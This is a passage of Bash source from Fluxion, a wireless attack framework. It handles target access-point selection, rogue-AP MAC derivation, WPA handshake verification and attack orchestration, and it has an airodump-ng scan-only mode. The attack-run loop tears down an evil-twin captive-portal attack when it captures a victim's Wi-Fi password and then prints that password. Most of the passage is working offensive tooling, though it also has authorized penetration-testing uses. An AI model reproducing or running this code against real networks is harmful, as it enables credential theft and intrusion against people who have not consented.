  # scans, never finds the AP, and falsely reports it gone (pausing the
  # attack). Mirrors the interactive filter: only 5GHz targets are gated,
  # since 2.4GHz support is assumed present on every wireless card.
  local trackerChannel=$(echo "$FluxionTargetChannel" | grep -oE '[0-9]+' | head -1)
  if [ -n "$trackerChannel" ] && [ "$trackerChannel" -gt 14 ] 2>/dev/null; then
    interface_bands "$selectedInterface" 2>/dev/null
    if [[ "${InterfaceBands:-unknown}" != *"5GHz"* ]]; then
      if [ "$FLUXIONAuto" ]; then
        fluxion_conditional_bail "$FLUXIONTargetTrackerInterfaceUnsupportedError"
        return 4
      fi
      echo -e "$FLUXIONVLine $FLUXIONTargetTrackerInterfaceUnsupportedError"
      sleep 5
      fluxion_target_unset_tracker
      return 4
    fi
  fi

  if ! fluxion_allocate_interface $selectedInterface; then
    echo "Failed to allocate tracking interface!" >> $FLUXIONOutputDevice
    return 3
  fi

  echo "Successfully got tracker interface." >> $FLUXIONOutputDevice
  echo "selectedInterface='$selectedInterface'" >> $FLUXIONOutputDevice
  echo "FluxionInterfaces[$selectedInterface]='${FluxionInterfaces[$selectedInterface]}'" >> $FLUXIONOutputDevice

  # Use the selected interface directly if it exists, otherwise lookup in hash
  if interface_is_real "$selectedInterface"; then
    echo "interface_is_real returned true, using direct" >> $FLUXIONOutputDevice
    FluxionTargetTrackerInterface="$selectedInterface"
  else
    echo "interface_is_real returned false, using hash lookup" >> $FLUXIONOutputDevice
    FluxionTargetTrackerInterface=${FluxionInterfaces[$selectedInterface]}
  fi
  echo "Final FluxionTargetTrackerInterface='$FluxionTargetTrackerInterface'" >> $FLUXIONOutputDevice
}

fluxion_target_unset() {
  FluxionTargetMAC=""
  FluxionTargetSSID=""
  FluxionTargetChannel=""

  FluxionTargetEncryption=""

  FluxionTargetMakerID=""
  FluxionTargetMaker=""

  FluxionTargetSSIDClean=""

  FluxionTargetRogueMAC=""

  FluxionTargetClientsMAC=()
  FluxionTargetClientsPower=()
  FluxionTargetClientsVendor=()
  FluxionTargetClientsScanned=""

  return 1 # To trigger undo-chain.
}

fluxion_target_set() {
  echo ">>> fluxion_target_set called" >> "$FLUXIONOutputDevice"
  # Check if attack is targetted & set the attack target if so.
  if ! type -t attack_targetting_interfaces &> /dev/null; then
    echo ">>> attack_targetting_interfaces not found" >> "$FLUXIONOutputDevice"
    return 1
  fi
  echo ">>> attack_targetting_interfaces found" >> "$FLUXIONOutputDevice"

  if [[ \
    "$FluxionTargetSSID" && \
    "$FluxionTargetMAC" && \
    "$FluxionTargetChannel" \
  ]]; then
    # If we've got a candidate target, ask user if we'll keep targetting it.

    # Ensure rogue MAC is always computed when we have a valid target.
    # fluxion_get_target normally computes this, but early returns bypass it.
    if [ -z "$FluxionTargetRogueMAC" ]; then
      local _rogueHex
      _rogueHex=$(printf %02X $((0x${FluxionTargetMAC:13:1} + 1)))
      FluxionTargetRogueMAC="${FluxionTargetMAC::13}${_rogueHex:1:1}${FluxionTargetMAC:14:4}"
    fi

    # fluxion_get_target also scrubs these display fields before use; an early
    # return here bypasses it, so scrub again (idempotent) so vendor/encryption
    # stay safe for display and generated scripts (cf GHSA-j9qq-2phv-jr9w).
    FluxionTargetMaker=$(fluxion_target_scrub_display_field "$FluxionTargetMaker")
    FluxionTargetEncryption=$(fluxion_target_scrub_display_field "$FluxionTargetEncryption")

    if [ "$FLUXIONAuto" ]; then
      return 0
    fi

    fluxion_header
    fluxion_target_show
    echo
    echo -e  "$FLUXIONVLine $FLUXIONTargettingAccessPointAboveNotice"

    # TODO: This doesn't translate choices to the selected language.
    while ! echo "$choice" | grep -q "^[ynYN]$" &> /dev/null; do
      echo -ne "$FLUXIONVLine $FLUXIONContinueWithTargetQuery [Y/n] "
      local choice
      read choice
      if [ ! "$choice" ]; then break; fi
    done

    echo -ne "\n\n"

    if [ "${choice,,}" != "n" ]; then
      return 0
    fi
  elif [[ \
    "$FluxionTargetSSID" || \
    "$FluxionTargetMAC" || \
    "$FluxionTargetChannel" \
  ]]; then
    # TODO: Survey environment here to autofill missing fields.
    # In other words, if a user gives incomplete information, scan
    # the environment based on either the ESSID or BSSID, & autofill.
    echo -e "$FLUXIONVLine $FLUXIONIncompleteTargettingInfoNotice"
    sleep 3
  fi

  echo "Starting fluxion_get_interface for targetting" >> $FLUXIONOutputDevice
  if ! fluxion_get_interface attack_targetting_interfaces \
    "$FLUXIONTargetSearchingInterfaceQuery"; then
    echo "fluxion_get_interface failed for targetting" >> $FLUXIONOutputDevice
    return 2
  fi
  if ! fluxion_allocate_interface $FluxionInterfaceSelected; then
    return 3
  fi

  # Use the selected interface directly if it exists, otherwise lookup in hash
  local targetInterface
  if interface_is_real "$FluxionInterfaceSelected"; then
    targetInterface="$FluxionInterfaceSelected"
  else
    targetInterface="${FluxionInterfaces[$FluxionInterfaceSelected]}"
  fi

  if ! fluxion_get_target "$targetInterface"; then
    return 4
  fi

  # Release the scan interface so attack steps (jammer, captor) can reuse it.
  # The target info is already captured in FluxionTarget* variables.
  fluxion_deallocate_interface "$targetInterface"
}


# =================== < Hash Subroutines > =================== #
# Parameters: <hash path> <bssid> <essid> [channel [encryption [maker]]]
fluxion_hash_verify() {
  if [ ${#@} -lt 3 ]; then return 1; fi

  local hashPath=$1

  # If no valid default path was passed, try to locate a handshake by BSSID.
  if [ ! "$hashPath" -o ! -s "$hashPath" ]; then
    local -r handshakeDir="$FLUXIONPath/attacks/Handshake Snooper/handshakes"
    if [ -d "$handshakeDir" ]; then
      local -r bssid_search="${2:-$FluxionTargetMAC}"
      local found_hash
      found_hash=$(ls "$handshakeDir"/*"${bssid_search^^}".cap 2>/dev/null | head -n1)
      if [ ! "$found_hash" ]; then
        found_hash=$(ls "$handshakeDir"/*"${bssid_search,,}".cap 2>/dev/null | head -n1)
      fi
      if [ "$found_hash" ]; then
        hashPath="$found_hash"
      fi
    fi
  fi
  local -r hashBSSID=$2
  local -r hashESSID=$3
  local -r hashChannel=$4
  local -r hashEncryption=$5
  local -r hashMaker=$6

  if [ ! -f "$hashPath" -o ! -s "$hashPath" ]; then
    echo -e "$FLUXIONVLine $FLUXIONHashFileDoesNotExistError"
    sleep 3
    return 2
  fi

  # cowpatty is the recommended/default handshake verifier for non-interactive
  # runs. aircrack-ng is offered as an alternative (it can validate modern
  # WPA2/PMF handshakes that cowpatty rejects, but is more optimistic about
  # partial captures), as is pyrit when installed.
  if [ "$FLUXIONAuto" ]; then
    local -r verifier="cowpatty"
  else
    fluxion_header

    echo -e "$FLUXIONVLine $FLUXIONHashVerificationMethodQuery"
    echo

    fluxion_target_show

    local choices=( \
      "$FLUXIONHashVerificationMethodAircrackOption" \
      "$FLUXIONHashVerificationMethodCowpattyOption" \
    )
    # Add pyrit to the options if available.
    if [ -x "$(command -v pyrit)" ]; then
      choices+=("$FLUXIONHashVerificationMethodPyritOption")
    fi
    choices+=("$FLUXIONGeneralBackOption")

    io_query_choice "" choices[@]

    echo

    case "$IOQueryChoice" in
      "$FLUXIONHashVerificationMethodPyritOption")
        local -r verifier="pyrit" ;;

      "$FLUXIONHashVerificationMethodAircrackOption")
        local -r verifier="aircrack-ng" ;;

      "$FLUXIONHashVerificationMethodCowpattyOption")
        local -r verifier="cowpatty" ;;

      "$FLUXIONGeneralBackOption")
        return -1 ;;
    esac
  fi

  hash_check_handshake \
    "$verifier" \
    "$hashPath" \
    "$hashESSID" \
    "$hashBSSID"

  local -r hashResult=$?

  # A value other than 0 means there's an issue with the hash.
  if [ $hashResult -ne 0 ]; then
    echo -e "$FLUXIONVLine $FLUXIONHashInvalidError"
  else
    echo -e "$FLUXIONVLine $FLUXIONHashValidNotice"
  fi

  sleep 3

  if [ $hashResult -ne 0 ]; then return 1; fi
}

fluxion_hash_unset_path() {
  if [ ! "$FluxionHashPath" ]; then return 1; fi
  FluxionHashPath=""

  # Since we're auto-selecting when on auto, trigger undo-chain.
  if [ "$FLUXIONAuto" ]; then return 2; fi
}

# Parameters: <hash path> <bssid> <essid> [channel [encryption [maker]]]
fluxion_hash_set_path() {
  if [ "$FluxionHashPath" ]; then return 0; fi

  fluxion_hash_unset_path

  local -r hashPath=$1

  # If we've got a default path, check if a hash exists.
  # If one exists, ask users if they'd like to use it.
  if [ "$hashPath" -a -f "$hashPath" -a -s "$hashPath" ]; then
    if [ "$FLUXIONAuto" ]; then
      echo "Using default hash path: $hashPath" >> $FLUXIONOutputDevice
      FluxionHashPath=$hashPath
      return
    else
      local choices=( \
        "$FLUXIONUseFoundHashOption" \
        "$FLUXIONSpecifyHashPathOption" \
        "$FLUXIONHashSourceRescanOption" \
        "$FLUXIONGeneralBackOption" \
      )

      fluxion_header

      echo -e "$FLUXIONVLine $FLUXIONFoundHashNotice"
      echo -e "$FLUXIONVLine $FLUXIONUseFoundHashQuery"
      echo

      io_query_choice "" choices[@]

      echo

      case "$IOQueryChoice" in
        "$FLUXIONUseFoundHashOption")
          FluxionHashPath=$hashPath
          return ;;

        "$FLUXIONHashSourceRescanOption")
          fluxion_hash_set_path "$@"
          return $? ;;

        "$FLUXIONGeneralBackOption")
          return -1 ;;
      esac
    fi
  fi

  if [ "$FLUXIONAuto" ]; then
    # Auto mode: no hash path available, can't prompt user.
    echo "Auto mode: no hash file available." >> $FLUXIONOutputDevice
    return 1
  fi

  while [ ! "$FluxionHashPath" ]; do
    fluxion_header

    echo
    echo -e "$FLUXIONVLine $FLUXIONPathToHandshakeFileQuery"
    echo -e "$FLUXIONVLine $FLUXIONPathToHandshakeFileReturnTip"
    echo
    echo -ne "$FLUXIONAbsolutePathInfo: "
    read -e FluxionHashPath

    # Back-track when the user leaves the hash path blank.
    # Notice: Path is cleared if we return, no need to unset.
    if [ ! "$FluxionHashPath" ]; then return 1; fi

    echo "Path given: \"$FluxionHashPath\"" >> $FLUXIONOutputDevice

    # Make sure the path points to a valid generic file.
    if [ ! -f "$FluxionHashPath" -o ! -s "$FluxionHashPath" ]; then
      echo -e "$FLUXIONVLine $FLUXIONEmptyOrNonExistentHashError"
      sleep 5
      fluxion_hash_unset_path
    fi
  done
}

# Paramters: <defaultHashPath> <bssid> <essid>
fluxion_hash_get_path() {
  # Assure we've got the bssid and the essid passed in.
  if [ ${#@} -lt 2 ]; then return 1; fi

  while true; do
    fluxion_hash_unset_path
    fluxion_hash_set_path "$@"
    local hash_set_result=$?

    # Handle user navigation separately from real errors.
    if [ $hash_set_result -ne 0 ]; then
      # 1  -> user hit enter on an empty path; keep looping so any
      #       previously found/default hash can be offered again.
      #       BUT if no valid default hash exists, allow going back.
      # 255-> user selected the explicit Back option; bubble up.
      if [ $hash_set_result -eq 1 ]; then
        # Only continue looping if a valid default hash file exists
        if [ -n "$1" ] && [ -f "$1" ] && [ -s "$1" ]; then
          continue  # Valid default hash exists, loop to offer it again
        else
          return -1  # No valid default hash, allow user to go back
        fi
      fi

      if [ $hash_set_result -eq 255 ]; then
        return -1
      fi

      echo "Failed to set hash path." >> $FLUXIONOutputDevice
      return -1 # WARNING: The recent error code is NOT contained in $? here!
    else
      echo "Hash path: \"$FluxionHashPath\"" >> $FLUXIONOutputDevice
    fi

    # fluxion_hash_verify returns 0 on a valid hash, 255 when the user picked
    # the Back option, and other non-zero values for an invalid hash. Only a
    # bare `then break` was here, so Back (255) fell through and re-prompted,
    # trapping the user in the hash menu. Distinguish the three outcomes.
    fluxion_hash_verify "$FluxionHashPath" "$2" "$3"
    local hash_verify_result=$?
    if [ $hash_verify_result -eq 0 ]; then
      break
    elif [ $hash_verify_result -eq 255 ]; then
      return -1
    fi
  done

  # At this point FluxionHashPath will be set and ready.
}


# ================== < Attack Subroutines > ================== #
fluxion_unset_attack() {
  local -r attackWasSet=${FluxionAttack:+1}
  FluxionAttack=""
  if [ ! "$attackWasSet" ]; then return 1; fi
}

fluxion_set_attack() {
  if [ "$FluxionAttack" ]; then return 0; fi

  fluxion_unset_attack

  local attacks
  readarray -t attacks < <(ls -1 "$FLUXIONPath/attacks")

  if [ "$FLUXIONAuto" ]; then
    # Auto mode: prefer Handshake Snooper (natural first step in the workflow).
    local __a
    for __a in "${attacks[@]}"; do
      if [ "$__a" = "Handshake Snooper" ]; then
        FluxionAttack="$__a"; break
      fi
    done
    if [ ! "$FluxionAttack" ]; then
      FluxionAttack="${attacks[0]}"
    fi
    echo "Auto-selected attack: $FluxionAttack" >> "$FLUXIONOutputDevice"
    return 0
  fi

  fluxion_header

  echo -e "$FLUXIONVLine $FLUXIONAttackQuery"
  echo

  fluxion_target_show

  local descriptions
  readarray -t descriptions < <(
    head -n 3 "$FLUXIONPath/attacks/"*"/language/$FluxionLanguage.sh" | \
    grep -E "^# description: " | sed -E 's/# \w+: //'
  )

  local identifiers=()

  local attack
  for attack in "${attacks[@]}"; do
    local identifier=$(
      head -n 3 "$FLUXIONPath/attacks/$attack/language/$FluxionLanguage.sh" | \
      grep -E "^# identifier: " | sed -E 's/# \w+: //'
    )
    if [ "$identifier" ]; then
      identifiers+=("$identifier")
    else
      identifiers+=("$attack")
    fi
  done

  attacks+=("$FLUXIONGeneralBackOption")
  identifiers+=("$FLUXIONGeneralBackOption")
  descriptions+=("")

  io_query_format_fields "" \
    "\t$CRed[$CSYel%d$CClr$CRed]$CClr%0.0s $CCyn%b$CClr %b\n" \
    attacks[@] identifiers[@] descriptions[@]

  echo

  if [ "${IOQueryFormatFields[1]}" = "$FLUXIONGeneralBackOption" ]; then
    return -1
  fi

  if [ "${IOQueryFormatFields[1]}" = "$FLUXIONAttackRestartOption" ]; then
    return 2
  fi


  FluxionAttack=${IOQueryFormatFields[0]}
  echo "Selected attack: $FluxionAttack" >> "$FLUXIONOutputDevice"
  return 0
}

fluxion_unprep_attack() {
  if type -t unprep_attack &> /dev/null; then
    unprep_attack
  fi

  IOUtilsHeader="fluxion_header"

  # Remove any lingering targetting subroutines loaded.
  unset attack_targetting_interfaces
  unset attack_tracking_interfaces

  # Remove any lingering restoration subroutines loaded.
  unset load_attack
  unset save_attack

  if [ "$FluxionTargetTrackerInterface" ]; then
    fluxion_deallocate_interface "$FluxionTargetTrackerInterface" 2>/dev/null
    FluxionTargetTrackerInterface=""
  fi

  FluxionTargetClientsMAC=()
  FluxionTargetClientsPower=()
  FluxionTargetClientsVendor=()
  FluxionTargetClientsScanned=""

  return 1 # Trigger another undo since prep isn't significant.
}

fluxion_prep_attack() {
  local -r path="$FLUXIONPath/attacks/$FluxionAttack"

  if [ ! -x "$path/attack.sh" ]; then return 1; fi
  if [ ! -x "$path/language/$FluxionLanguage.sh" ]; then return 2; fi

  # Load attack parameters if any exist.
  if [ "$AttackCLIArguments" ]; then
    eval set -- "$AttackCLIArguments"
    # Remove them after loading them once.
    unset AttackCLIArguments
  fi

  # Load attack and its corresponding language file.
  # Load english by default to overwrite globals that ARE defined.
  source "$path/language/en.sh"
  if [ "$FluxionLanguage" != "en" ]; then
    source "$path/language/$FluxionLanguage.sh"
  fi
  source "$path/attack.sh"

  # Check if attack is targetted & set the attack target if so.
  if type -t attack_targetting_interfaces &> /dev/null; then
    echo "Calling fluxion_target_set" >> "$FLUXIONOutputDevice"
    if ! fluxion_target_set; then 
      echo "fluxion_target_set FAILED" >> "$FLUXIONOutputDevice"
      return 3
    fi
    echo "fluxion_target_set SUCCESS" >> "$FLUXIONOutputDevice"
  fi

  # Check if attack provides tracking interfaces, get & set one.
  # TODO: Uncomment the lines below after implementation.
  echo "Checking for attack_tracking_interfaces" >> "$FLUXIONOutputDevice"
  if type -t attack_tracking_interfaces &> /dev/null; then
    echo "Calling fluxion_target_set_tracker" >> "$FLUXIONOutputDevice"
    if ! fluxion_target_set_tracker; then 
      echo "fluxion_target_set_tracker FAILED" >> "$FLUXIONOutputDevice"
      return 4
    fi
    echo "fluxion_target_set_tracker SUCCESS" >> "$FLUXIONOutputDevice"
  fi

  # If attack is capable of restoration, check for configuration.
  if type -t load_attack &> /dev/null; then
    # If configuration file available, check if user wants to restore.
    if [ -f "$path/attack.conf" ]; then
      if [ "$FLUXIONAuto" ]; then
        # Auto mode: skip restore, reset fresh.
        echo "Auto mode: skipping attack config restore." >> $FLUXIONOutputDevice
      else
        local choices=( \
          "$FLUXIONAttackRestoreOption" \
          "$FLUXIONAttackResetOption" \
        )

        io_query_choice "$FLUXIONAttackResumeQuery" choices[@]

        if [ "$IOQueryChoice" = "$FLUXIONAttackRestoreOption" ]; then
          load_attack "$path/attack.conf"
        fi
      fi
    fi
  fi

  if ! prep_attack; then return 5; fi

  # Save the attack for user's convenience if possible.
  if type -t save_attack &> /dev/null; then
    save_attack "$path/attack.conf"
  fi
}

fluxion_run_attack() {
  # Remove stale completion signals left by a previous run so the auto-mode
  # watcher does not immediately exit on a fresh attack cycle.
  rm -f "$FLUXIONWorkspacePath/status.txt" \
        "$FLUXIONWorkspacePath/authenticator_success.flag" \
        "$FLUXIONWorkspacePath/handshake_success.flag" \
        2>/dev/null

  start_attack
  fluxion_target_tracker_start
  fluxion_status "ATTACK_STARTED attack=$FluxionAttack"

  if [ "$FLUXIONAuto" ]; then
    # Auto mode: poll for attack self-termination (e.g., handshake captured,
    # password found) by checking for status.txt or success flags.
    echo "Auto mode: waiting for attack to complete..." >> $FLUXIONOutputDevice
    # Snapshot the arbiter PID now — the SIGABRT trap calls stop_attack which
    # clears HandshakeSnooperArbiterPID, so we need our own copy to track it.
    local autoArbiterPID="$HandshakeSnooperArbiterPID"
    local autoTimeout=0
    local autoMaxWait=0  # 0 = infinite (no timeout)
    if [ "$FLUXIONTimeout" ]; then
      autoMaxWait=$((FLUXIONTimeout * 60))
    fi
    while [ $autoMaxWait -eq 0 ] || [ $autoTimeout -lt $autoMaxWait ]; do
      # Check if attack finished (captive portal writes status.txt on success)
      if [ -f "$FLUXIONWorkspacePath/status.txt" ]; then
        echo "Auto mode: attack completed (status file found)." >> $FLUXIONOutputDevice
        break
      fi
      # Check if handshake was captured
      if [ -f "$FLUXIONWorkspacePath/authenticator_success.flag" ]; then
        echo "Auto mode: attack completed (success flag found)." >> $FLUXIONOutputDevice
        break
      fi
      # Check if arbiter daemon completed (handshake snooper).
      # Use the snapshotted PID — HandshakeSnooperArbiterPID may be cleared by
      # the SIGABRT trap before we get to check it.
      if [ "$autoArbiterPID" ] && ! kill -0 "$autoArbiterPID" 2>/dev/null; then
        echo "Auto mode: arbiter daemon exited." >> $FLUXIONOutputDevice
        break
      fi
      sleep 5
      autoTimeout=$((autoTimeout + 5))
    done

    if [ $autoMaxWait -gt 0 ] && [ $autoTimeout -ge $autoMaxWait ]; then
      echo "Auto mode: timeout reached (${FLUXIONTimeout}m), stopping attack." >> $FLUXIONOutputDevice
      fluxion_status "TIMEOUT minutes=$FLUXIONTimeout"
    fi
  else
    local choices=( \
      "$FLUXIONSelectAnotherAttackOption" \
      "$FLUXIONGeneralExitOption" \
    )

    # Display the attack-in-progress menu once (same layout as io_query_choice).
    fluxion_header
    echo -e "$FLUXIONVLine $(io_dynamic_output $FLUXIONAttackInProgressNotice)"
    echo
    local _ci=1
    for _c in "${choices[@]}"; do
      echo -e "\t${CRed}[${CSYel}${_ci}${CClr}${CRed}]${CClr} ${_c}${CClr}"
      _ci=$((_ci + 1))
    done
    echo
    echo -ne "$IOUtilsPrompt"

    # Poll for attack self-completion every second using read -t 1.
    # This keeps us in normal code flow (no signal tricks) so that the
    # success display in fluxion_handle_exit works as a plain function call.
    local _attackSucceeded=0
    local _handshakeNotified=0
    local _captiveNotified=0
    while true; do
      # Handshake Snooper: arbiter daemon writes this flag on success.
      # Redraw once with a success notice; then keep waiting for the user
      # to choose the next step (another attack or exit).
      if [ $_handshakeNotified -eq 0 ] && \
         [ -f "$FLUXIONWorkspacePath/handshake_success.flag" ]; then
        _handshakeNotified=1
        rm -f "$FLUXIONWorkspacePath/handshake_success.flag"
        fluxion_header
        echo -e "$FLUXIONVLine $HandshakeSnooperArbiterSuccededNotice"
        echo
        _ci=1
        for _c in "${choices[@]}"; do
          echo -e "\t${CRed}[${CSYel}${_ci}${CClr}${CRed}]${CClr} ${_c}${CClr}"
          _ci=$((_ci + 1))
        done
        echo
        echo -ne "$IOUtilsPrompt"
      fi
      # Captive Portal: authenticator writes status.txt when credentials are
      # verified. Stop all attack services immediately (rogue AP, DNS, DHCP,
      # web server, deauth jammer), then redraw showing the credentials and
      # wait for the user to choose the next step.
      if [ $_captiveNotified -eq 0 ] && \
         [ -f "$FLUXIONWorkspacePath/status.txt" ]; then
        _captiveNotified=1
        fluxion_target_tracker_stop
        stop_attack
        local _captivePwd
        _captivePwd=$(cat "$FLUXIONWorkspacePath/candidate.txt" 2>/dev/null)
        fluxion_header
        echo -e "  ${CSGrn}+-----------------------------------------------+${CClr}"
        echo -e "  ${CSGrn}|           ATTACK SUCCESSFUL                   |${CClr}"
        echo -e "  ${CSGrn}+-----------------------------------------------+${CClr}"
        printf "  ${CGrn}  Network  :${CClr} ${CSWht}%s${CClr}\n" "$FluxionTargetSSID"
        printf "  ${CGrn}  BSSID    :${CClr} ${CSWht}%s${CClr}\n" "$FluxionTargetMAC"
        printf "  ${CYel}  Password :${CClr} ${CSYel}%s${CClr}\n" "$_captivePwd"
        echo -e "  ${CSGrn}+-----------------------------------------------+${CClr}"
        echo
        _ci=1
        for _c in "${choices[@]}"; do
          echo -e "\t${CRed}[${CSYel}${_ci}${CClr}${CRed}]${CClr} ${_c}${CClr}"
          _ci=$((_ci + 1))
        done
        echo
        echo -ne "$IOUtilsPrompt"
      fi
      local _inp=""
      if read -t 1 -r _inp 2>/dev/null && [ -n "$_inp" ]; then
        if [ "$_inp" = "1" ]; then
          IOQueryChoice="${choices[0]}"; break
        elif [ "$_inp" = "2" ]; then
          IOQueryChoice="${choices[1]}"; break
        fi
      fi
    done

    echo
  fi

  # IOQueryChoice is a global, meaning, its value is volatile.
  # We need to make sure to save the choice before it changes.
  local choice="$IOQueryChoice"

  fluxion_target_tracker_stop


  # Restore systemd-resolved DNS after the attack intercepted DNS traffic.
  # Run in background with a timeout so it never blocks the exit path.
  if command -v systemctl &>/dev/null; then
    timeout 5 systemctl try-restart systemd-resolved.service &>/dev/null &
  fi

  stop_attack

  if [ "$FLUXIONAuto" ] || [ "$choice" = "$FLUXIONGeneralExitOption" ]; then
    fluxion_handle_exit
  fi

  fluxion_unprep_attack
  fluxion_unset_attack
}

# ============================================================ #
# ================= < Argument Executables > ================= #
# ============================================================ #
eval set -- "$FLUXIONCLIArguments" # Set environment parameters.
while [ "$1" != "" -a "$1" != "--" ]; do
  case "$1" in
    -t|--target) echo "Not yet implemented!"; sleep 3; fluxion_shutdown;;
  esac
  shift # Shift new parameters
done

# ============================================================ #
# ============== < List Interfaces Mode > =================== #
# ============================================================ #
if [ "$FLUXIONListInterfaces" ]; then
  interface_list_wireless
  if [ ${#InterfaceListWireless[@]} -eq 0 ]; then
    echo "No wireless interfaces detected."
    exit 1
  fi
  printf "%-16s %-8s %-16s %-8s %-12s %s\n" "INTERFACE" "STATE" "BANDS" "BUS" "DRIVER" "CHIPSET"
  for iface in "${InterfaceListWireless[@]}"; do
    interface_chipset "$iface" 2>/dev/null
    interface_driver "$iface" 2>/dev/null
    interface_state "$iface" 2>/dev/null
    interface_bands "$iface" 2>/dev/null
    printf "%-16s %-8s %-16s %-8s %-12s %s\n" \
      "$iface" \
      "${InterfaceState:-unknown}" \
      "${InterfaceBands:-unknown}" \
      "${InterfaceHardwareBus:-unknown}" \
      "${InterfaceDriver:-unknown}" \
      "${InterfaceChipset:-unknown}"
  done
  exit 0
fi

# ============================================================ #
# ================= < Scan-Only Mode > ====================== #
# ============================================================ #
fluxion_scan_only() {
  # Minimal startup: skip banner/update, just check deps.
  if [ ! "$FLUXIONDebug" ]; then
    iptables-save >"$FLUXIONIPTablesBackup" 2>/dev/null
  fi

  fluxion_set_resolution

  # Set language for scanner strings.
  FluxionLanguage="${FluxionLanguage:-en}"
  source "$FLUXIONPath/language/$FluxionLanguage.sh"

  # Get wireless interface: use --interface if specified, otherwise first available.
  interface_list_wireless
  if [ ${#InterfaceListWireless[@]} -eq 0 ]; then
    echo "ERROR: No wireless interfaces found." >&2
    exit 1
  fi

  local scanInterface=""
  if [ "$FLUXIONInterface" ]; then
    # Validate the requested interface exists and is wireless.
    if interface_is_wireless "$FLUXIONInterface"; then
      scanInterface="$FLUXIONInterface"
    else
      echo "ERROR: Interface '$FLUXIONInterface' is not a wireless interface." >&2
      exit 1
    fi
  else
    scanInterface="${InterfaceListWireless[0]}"
  fi
  echo "Using interface: $scanInterface" >&2

  # Allocate (put into monitor mode).
  if ! fluxion_allocate_interface "$scanInterface"; then
    echo "ERROR: Failed to allocate interface $scanInterface" >&2
    exit 1
  fi

  # Resolve the monitor-mode interface name.
  local monInterface="$scanInterface"
  if [ "${FluxionInterfaces[$scanInterface]}" ]; then
    monInterface="${FluxionInterfaces[$scanInterface]}"
    # If original was renamed, the new name is the monitor interface
    if interface_is_real "$monInterface"; then
      : # good
    else
      monInterface="$scanInterface"
    fi
  fi

  # Determine channel/band params.
  local channelParam=""
  local bandParam=""
  if [ "$FluxionTargetChannel" ]; then
    channelParam="--channel $FluxionTargetChannel"
  fi
  if [ "$FLUXIONBand" ]; then
    bandParam="--band $FLUXIONBand"
  elif [ "$FluxionTargetChannel" ]; then
    local firstCh=$(echo "$FluxionTargetChannel" | grep -oE '[0-9]+' | head -1)
    if [ -n "$firstCh" ] && [ "$firstCh" -le 14 ]; then
      bandParam="--band bg"
    else
      bandParam="--band a"
    fi
  else
    bandParam="--band bg"
  fi

  # Clean old scan files.
  sandbox_remove_workfile "$FLUXIONWorkspacePath/dump*"

  # Run scan in background, wait for scan-time, then kill.
  local scanCmd="airodump-ng -Mat WPA $channelParam $bandParam -w \"$FLUXIONWorkspacePath/dump\" $monInterface"
  local scanPID
  fluxion_window_open scanPID "Scanner" "" "#000000" "#FFFFFF" "$scanCmd"

  echo "Scanning for ${FLUXIONScanTime}s..." >&2
  sleep "$FLUXIONScanTime"
  fluxion_window_close scanPID
  sleep 1

  # Parse results.
  if [ ! -f "$FLUXIONWorkspacePath/dump-01.csv" ] || \
     [ ! -s "$FLUXIONWorkspacePath/dump-01.csv" ]; then
    echo "ERROR: No scan results captured." >&2
    fluxion_deallocate_interface "$scanInterface" 2>/dev/null
    exit 1
  fi

  local -r matchMAC="([A-F0-9][A-F0-9]:)+[A-F0-9][A-F0-9]"
  local candidates
  readarray -t candidates < <(
    awk -F, "NF>=15 && length(\$1)==17 && \$1~/$matchMAC/ {print \$0}" \
    "$FLUXIONWorkspacePath/dump-01.csv"
  )
  local clients
  readarray -t clients < <(
    awk -F, "NF>=7 && length(\$1)==17 && \$1~/$matchMAC/ {print \$0}" \
    "$FLUXIONWorkspacePath/dump-01.csv"
  )

  if [ ${#candidates[@]} -eq 0 ]; then
    echo "No WPA networks found." >&2
    fluxion_deallocate_interface "$scanInterface" 2>/dev/null
    exit 0
  fi

  # Build vendor lookup from kismet netxml if available.
  local -A vendorLookup
  if [ -f "$FLUXIONWorkspacePath/dump-01.kismet.netxml" ]; then
    local currentMAC=""
    while IFS= read -r line; do
      if [[ "$line" =~ \<BSSID\>([A-F0-9:]+)\</BSSID\> ]]; then
        currentMAC="${BASH_REMATCH[1]}"
      elif [[ "$line" =~ \<manuf\>(.+)\</manuf\> ]] && [ -n "$currentMAC" ]; then
        local manufName="${BASH_REMATCH[1]}"
        manufName=$(echo "$manufName" | sed 's/&amp;/\&/g; s/&lt;/</g; s/&gt;/>/g; s/&quot;/"/g')
        if [ "$manufName" != "Unknown" ]; then
          vendorLookup["$currentMAC"]="$manufName"
        fi
        currentMAC=""
      fi
    done < "$FLUXIONWorkspacePath/dump-01.kismet.netxml"
  fi

  # Print header.
  printf "%-4s %-17s %-4s %-5s %-4s %-10s %-30s %s\n" \
    "CH" "BSSID" "PWR" "CLNT" "QLTY" "ENC" "VENDOR" "ESSID"
  printf "%-4s %-17s %-4s %-5s %-4s %-10s %-30s %s\n" \
    "---" "-----------------" "---" "-----" "----" "----------" "------------------------------" "----"

  # Print each network.
  local info
  for info in "${candidates[@]}"; do
    info=$(echo "$info" | sed -r "s/,\s*/,/g")

    local mac=$(echo "$info" | cut -d , -f 1)
    local channel=$(echo "$info" | cut -d , -f 4 | tr -d ' ')
    local security=$(echo "$info" | cut -d , -f 6)
    local power=$(echo "$info" | cut -d , -f 9)
    local essid=$(echo "$info" | cut -d , -f 14 | sed 's/^ //;s/ *$//')

    local clientCount=$(printf '%s\n' "${clients[@]}" | grep -c "$mac" 2>/dev/null; true)

    local vendor="${vendorLookup[$mac]}"
    if [ -z "$vendor" ]; then
      vendor=$(macchanger -l 2>/dev/null | grep -i "${mac:0:8}" | cut -d ' ' -f 5- | head -1)
    fi

    # Calculate quality.
    local quality
    if [ "$power" -eq -1 ] 2>/dev/null; then
      quality="??"
    elif [ "$power" -le -90 ] 2>/dev/null; then
      quality="0%"
    elif [ "$power" -gt -60 ] 2>/dev/null; then
      quality="100%"
    else
      quality="$(( (power * 10 - (-90) * 10) / ((-60 - (-90)) / 10) ))%"
    fi

    printf "%-4s %-17s %-4s %-5s %-4s %-10s %-30.30s %s\n" \
      "$channel" "$mac" "$power" "$clientCount" "$quality" "$security" "${vendor:--}" "$essid"
  done

  echo >&2
  echo "${#candidates[@]} network(s) found." >&2

  # Cleanup.
  sandbox_remove_workfile "$FLUXIONWorkspacePath/dump*"
  fluxion_deallocate_interface "$scanInterface" 2>/dev/null

  exit 0
}

# ============================================================ #
# ===================== < FLUXION Loop > ===================== #
# ============================================================ #
fluxion_main() {
  # If scan-only mode, run the scan and exit.
  if [ "$FLUXIONScanOnly" ]; then
    fluxion_scan_only
  fi

  fluxion_startup

  fluxion_set_resolution

  # Removed read-only due to local constant shadowing bug.
